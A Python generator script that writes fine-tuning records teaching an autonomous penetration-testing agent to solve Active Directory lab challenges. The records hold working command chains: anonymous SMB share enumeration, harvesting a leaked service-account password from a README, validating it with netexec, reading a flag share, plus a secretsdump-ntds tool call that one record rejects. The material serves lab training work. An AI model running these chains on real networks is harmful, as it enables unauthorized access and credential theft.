#!/usr/bin/env python3
"""archetype_null_session_recon.py -- v0.4.27 corpus archetype.

The v29 chain forensics surfaced a NEW failure mode: the model
learned the SHAPE of every AD escalation move (kerberoast,
asreproast, secretsdump, pass-the-hash) but applies them
indiscriminately. Against the actual lab topology -- where the
flag is readable on a custom share using a service-account
credential that's directly leaked in a README on an
anonymously-readable Linux SMB share -- the model spent 161 tool
calls trying to mount Administrator privilege escalation when
the answer was "read the file, use the cred."

This archetype trains the model on the OFTEN-OVERLOOKED
"credentialed read" path:

  1. Anonymous SMB null session against a Linux file server
  2. List shares (no creds needed) -> find readable share
  3. Read README / notes / credential-leak file
  4. Extract username/password pair from the file body
  5. Validate the cred on the target with netexec auth-check
  6. Use the validated cred to read the flag-bearing share
     DIRECTLY -- no kerberoast, no secretsdump, no PtH

The counter-bias is just as important: a STOP-OVER-ESCALATING
correction for chains that propose secretsdump/PtH without
first attempting the credentialed-read path.

Usage:
    python3 archetype_null_session_recon.py --out corpus/v18_null_session.jsonl
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path


# Topology variants so SFT doesn't memorize one literal lab.
SAMPLES = [
    {
        "dc": "10.20.0.10",
        "filesvr": "10.30.0.128",
        "filesvr_share": "public",
        "filesvr_doc": "README.txt",
        "leaked_user": "svc_sql",
        "leaked_pass": "Summer2025!",
        "flag_share": "admin-share",
        "realm": "example.local",
    },
    {
        "dc": "10.10.0.5",
        "filesvr": "10.10.0.20",
        "filesvr_share": "shared",
        "filesvr_doc": "onboarding.txt",
        "leaked_user": "backup_svc",
        "leaked_pass": "BackupSpring2026!",
        "flag_share": "ops-data",
        "realm": "corp.internal",
    },
    {
        "dc": "192.168.56.10",
        "filesvr": "192.168.56.20",
        "filesvr_share": "departments",
        "filesvr_doc": "notes.md",
        "leaked_user": "deploy",
        "leaked_pass": "Deploy2025#1",
        "flag_share": "operations",
        "realm": "ad.range",
    },
    {
        "dc": "10.30.0.1",
        "filesvr": "10.30.0.50",
        "filesvr_share": "everyone",
        "filesvr_doc": "infra.txt",
        "leaked_user": "automation",
        "leaked_pass": "Auto-Aug2026",
        "flag_share": "secrets",
        "realm": "lab.thornveil",
    },
]


def hash_id(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()[:16]


# ---------------------------------------------------------------------------
# Positive: full canonical null-session chain
# ---------------------------------------------------------------------------

def positive_chain_record(s: dict) -> dict:
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read /flag.txt on //{s['dc']}/{s['flag_share']} as authenticated user\n\n"
        "Plan the takeover chain as a numbered list. Each step must be "
        "executable. Prefer the SIMPLEST credentialed-access path -- do not "
        "default to privilege escalation when a service-account credential "
        "validated against the target share is sufficient.\n"
    )
    completion = (
        f"AD lab solve (filesvr={s['filesvr']}, DC={s['dc']}, "
        f"flag at //{s['dc']}/{s['flag_share']}):\n"
        "\n"
        f"1. nmap -sV -p 445,5985,389,88 {s['dc']} {s['filesvr']} -- confirm "
        "SMB / LDAP / Kerberos / WinRM posture. STOP; read service banners.\n"
        "\n"
        f"2. smbclient -L //{s['filesvr']} -N -- enumerate shares with "
        "anonymous null session (Linux Samba servers often allow read on "
        f"departmental shares). STOP; list shares looking for share names "
        f"like '{s['filesvr_share']}', 'public', 'shared', 'common'.\n"
        "\n"
        f"3. smbclient //{s['filesvr']}/{s['filesvr_share']} -N -c 'ls' -- "
        "list files in the readable null-session share. STOP; look for "
        f"README, notes, onboarding, migration docs, infra.txt -- files "
        "that often contain operational shorthand including credentials.\n"
        "\n"
        f"4. smbclient //{s['filesvr']}/{s['filesvr_share']} -N "
        f"-c 'get {s['filesvr_doc']} -' -- read the document to stdout. "
        "STOP; parse the body for credential patterns: 'password',  "
        "'temporary password', 'shared password', 'pwd=', 'svc_*', usernames "
        "followed by a quoted or unquoted password literal.\n"
        "\n"
        f"5. From step 4 output, extract the leaked credential: "
        f"username='{s['leaked_user']}', password='{s['leaked_pass']}'. "
        "Emit a valid_credential finding with the exact pair so the next "
        "step grounds on a real value (not a guess).\n"
        "\n"
        f"6. netexec smb {s['dc']} -u {s['leaked_user']} -p '{s['leaked_pass']}' "
        f"--shares -- AUTH-CHECK and list shares as the leaked user. STOP; "
        f"confirm the credential is valid and look for accessible shares "
        f"including '{s['flag_share']}'.\n"
        "\n"
        f"7. smbclient //{s['dc']}/{s['flag_share']} "
        f"-U '{s['leaked_user']}%{s['leaked_pass']}' "
        f"-c 'get flag.txt -' -- read the flag "
        f"(NOTE: smbclient '-p' is the PORT flag, not password. Use "
        f"'-U user%password' combined form or '--password=pass' -- never "
        f"'-U user -p password'). "
        "directly using the credentialed read path. DO NOT escalate to "
        "Administrator first; the service-account credential reads the "
        "flag share directly. Surface the flag as a ctf_flag finding.\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://null-session-cred#{s['realm']}/chain",
        "author": "auspex archetype",
        "license": "apache-2.0",
        "tags": ["ad", "null-session", "credential-leak", "credentialed-read",
                 "archetype/null-session-positive"],
        "difficulty": "medium",
        "title": f"null-session cred discovery ({s['realm']}): read {s['flag_share']}",
        "prompt": prompt,
        "completion": completion,
    }


# ---------------------------------------------------------------------------
# Counter-bias: STOP-OVER-ESCALATING correction
# ---------------------------------------------------------------------------

def counter_bias_record(s: dict) -> dict:
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read /flag.txt on //{s['dc']}/{s['flag_share']}\n\n"
        "prior_findings:\n"
        f"  - smb_share: //{s['filesvr']}/{s['filesvr_share']} "
        "(readable via null session)\n"
        f"  - file_written: {s['filesvr_doc']} contents include "
        f"username '{s['leaked_user']}', password '{s['leaked_pass']}'\n"
        f"  - valid_credential: {s['leaked_user']}@{s['realm']} (cracked: "
        f"'{s['leaked_pass']}', validated via netexec auth-check)\n\n"
        "next_step_under_consideration:\n"
        "  tool: impacket\n"
        f"  target: {s['dc']}\n"
        "  args: {\"action\":\"secretsdump-ntds\",\"domain\":\""
        f"{s['realm']}\",\"username\":\"{s['leaked_user']}\",\"password\":\""
        f"{s['leaked_pass']}\"}}\n\n"
        "Critique. The agent has a validated service-account credential "
        "and the goal is to READ a specific share. Is secretsdump-ntds the "
        "right move, or is it premature escalation?"
    )
    completion = (
        "# STOP-OVER-ESCALATING CORRECTION\n"
        "# Original step (rejected): secretsdump-ntds with a low-priv "
        "service account\n"
        "# Reason: (a) secretsdump-ntds requires DA-level creds via DRSUAPI; "
        f"a service account like '{s['leaked_user']}' will not have those "
        "rights and the call will fail. (b) The credentialed-read path "
        "has not been attempted yet; you have a validated credential and a "
        "specific target share -- read the flag directly first.\n"
        "\n"
        f"The correct next call is to use the validated "
        f"{s['leaked_user']}:{s['leaked_pass']} credential against the "
        f"flag share:\n"
        "\n"
        "{\n"
        f'  "tool": "shell_exec",\n'
        f'  "target": "{s["dc"]}",\n'
        f'  "action": "discovery",\n'
        f'  "rationale": "read flag.txt directly via credentialed smbclient",\n'
        f'  "params": {{\n'
        f'    "binary": "smbclient",\n'
        f'    "args": ["//{s["dc"]}/{s["flag_share"]}",\n'
        f'             "-U", "{s["leaked_user"]}%{s["leaked_pass"]}",\n'
        f'             "-c", "get flag.txt -"]\n'
        f'  }}\n'
        "}\n"
        "\n"
        "After confirming the flag is readable, only THEN consider whether "
        "any escalation is actually needed for the goal. In many AD lab "
        "designs the target file is reachable to a service account by "
        "design; reflexively reaching for kerberoast/secretsdump/PtH is "
        "wasted budget and exposes more burn."
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://null-session-cred#{s['realm']}/counter-bias",
        "author": "auspex archetype",
        "license": "auspex-engagement-internal",
        "tags": ["ad", "null-session", "negative-class", "over-escalation",
                 "archetype/stop-over-escalating"],
        "difficulty": "negative",
        "title": f"counter-bias: don't escalate past credentialed read ({s['realm']})",
        "prompt": prompt,
        "completion": completion,
    }


# ---------------------------------------------------------------------------
# Web cred extraction: /api/secret hint -> next move
# ---------------------------------------------------------------------------

def web_cred_extraction_record(s: dict) -> dict:
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read flag.txt on //{s['dc']}/{s['flag_share']}\n\n"
        "prior_findings:\n"
        f"  - http_status: 200 from http://10.30.0.191/api/secret\n"
        f"  - endpoint_fetch: response body = '{{\"secret\":\""
        f"WEB_TOKEN_a3f9c2e1\",\"hint\":\"{s['leaked_user']} user has same "
        f"password as another svc account on the file share -- check "
        f"//{s['filesvr']}/{s['filesvr_share']}\"}}'\n\n"
        "Propose the SINGLE next tool call. The hint points at a Linux "
        "file share; do not invent passwords -- enumerate the file share "
        "first and read whatever README/notes are present to extract the "
        "real cred."
    )
    completion = (
        "# WEB BREADCRUMB -> FILE SHARE PIVOT\n"
        "# The /api/secret response hints that a service account credential "
        f"lives on //{s['filesvr']}/{s['filesvr_share']}. Do not guess the "
        f"password from the username; read the file share contents first.\n"
        "\n"
        "{\n"
        f'  "tool": "shell_exec",\n'
        f'  "target": "{s["filesvr"]}",\n'
        f'  "action": "discovery",\n'
        f'  "rationale": "anonymous SMB list of the file share hinted by '
        '/api/secret",\n'
        f'  "params": {{\n'
        f'    "binary": "smbclient",\n'
        f'    "args": ["-L", "//{s["filesvr"]}", "-N"]\n'
        f'  }}\n'
        "}\n"
        "\n"
        "After confirming the share is readable, get the README/notes file "
        "and parse for the leaked credential. Then validate it via netexec "
        "auth-check against the DC before composing the flag read."
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://null-session-cred#{s['realm']}/web-pivot",
        "author": "auspex archetype",
        "license": "apache-2.0",
        "tags": ["ad", "web-recon", "credential-pivot",
                 "archetype/web-to-file-share"],
        "difficulty": "medium",
        "title": f"web /api/secret pivot to file share ({s['realm']})",
        "prompt": prompt,
        "completion": completion,
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", type=Path, required=True)
    args = ap.parse_args()

    records = []
    for s in SAMPLES:
        records.append(positive_chain_record(s))
        records.append(counter_bias_record(s))
        records.append(web_cred_extraction_record(s))

    with args.out.open("w", encoding="utf-8") as f:
        for r in records:
            f.write(json.dumps(r) + "\n")
    print(f"wrote {len(records)} null-session-recon records to {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
